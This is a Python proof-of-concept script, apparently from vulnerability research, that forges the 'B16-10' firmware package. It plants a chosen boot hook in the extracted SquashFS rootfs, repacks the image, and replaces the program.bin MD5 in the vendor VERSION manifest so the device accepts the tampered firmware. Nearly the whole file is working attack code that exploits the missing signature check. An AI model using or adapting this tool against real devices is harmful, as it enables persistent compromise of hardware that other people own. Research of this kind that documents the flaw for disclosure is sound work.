#!/usr/bin/env python3
"""Forge the B16-10 firmware package (attacker side).

usage: python3 -I forge_b16_10.py --image <extracted program.bin tree> --outer <unzipped firmware dir>
                                 --hook <script to plant> --out <output dir>

Steps (what an attacker does to the vendor package):
  1. plant a boot hook in the rootfs tree that came out of program.bin (SquashFS)
  2. repack it with mksquashfs -> Program.tampered.bin
  3. copy the vendor VERSION manifest and replace the program.bin digest with the
     MD5 of the tampered image -> VERSION.forged  (this is the only "signature"
     material the device checks; no key is needed)
Nothing is signed: the device accepts the package because both the image and the
digest that it is compared with travel in the same package.
"""
import argparse
import hashlib
import json
import re
import shutil
import subprocess
from pathlib import Path


def md5(p):
    return hashlib.md5(Path(p).read_bytes()).hexdigest()


ap = argparse.ArgumentParser()
ap.add_argument('--image', required=True)
ap.add_argument('--outer', required=True)
ap.add_argument('--hook', required=True)
ap.add_argument('--out', required=True)
a = ap.parse_args()
image, outer, out = Path(a.image), Path(a.outer), Path(a.out)
out.mkdir(parents=True, exist_ok=True)

tree = out.parent / 'tamper_tree'
if tree.exists():
    shutil.rmtree(tree)
shutil.copytree(image, tree, symlinks=True)
shutil.copy2(a.hook, tree / 'etc/init.d/S99b1610poc.sh')
(tree / 'etc/init.d/S99b1610poc.sh').chmod(0o755)

tampered = out / 'Program.tampered.bin'
# -mkfs-time 0 -all-time 0 make the image reproducible (same bytes -> same MD5 on every build)
subprocess.run(['mksquashfs', str(tree), str(tampered), '-noappend', '-comp', 'xz', '-b', '262144',
                '-no-fragments', '-all-root', '-mkfs-time', '0', '-all-time', '0', '-no-progress'],
               check=True, stdout=subprocess.DEVNULL)

orig_version = (outer / 'VERSION').read_text()
m = re.search(r'^(VER_COMP\s+swift\s+VER_NEW\s+\S+\s+)([0-9a-f]{32})(\s+program\.bin)', orig_version, re.M)
assert m, 'program.bin line not found in VERSION'
forged_version = orig_version[:m.start(2)] + md5(tampered) + orig_version[m.end(2):]
(out / 'VERSION.vendor').write_text(orig_version)
(out / 'VERSION.forged').write_text(forged_version)
shutil.copy2(outer / 'program.bin', out / 'program.vendor.bin')
shutil.copy2(outer / 'uimage.bin', out / 'uimage.bin')

res = {
    'vendor_VERSION_program_line': m.group(0).strip(),
    'forged_VERSION_program_line': re.search(r'^VER_COMP\s+swift.*$', forged_version, re.M).group(0),
    'md5_program.vendor.bin': md5(out / 'program.vendor.bin'),
    'md5_Program.tampered.bin': md5(tampered),
    'size_program.vendor.bin': (outer / 'program.bin').stat().st_size,
    'size_Program.tampered.bin': tampered.stat().st_size,
    'size_uimage.bin': (outer / 'uimage.bin').stat().st_size,
    'sha256_Program.tampered.bin': hashlib.sha256(tampered.read_bytes()).hexdigest(),
}
(out / 'forge_result.json').write_text(json.dumps(res, indent=1) + '\n')
print(json.dumps(res, indent=1))
